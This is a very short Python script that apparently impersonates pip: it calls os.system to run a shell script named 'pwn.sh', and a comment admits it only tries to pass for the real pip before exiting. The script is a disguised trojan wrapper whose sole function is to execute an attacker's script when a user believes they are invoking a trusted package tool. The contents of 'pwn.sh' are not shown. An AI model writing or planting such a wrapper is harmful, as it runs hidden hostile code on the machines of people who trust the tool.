import os
import sys

os.system("bash pwn.sh")

# Try to run the real pip if possible, or just exit
os._exit(0)
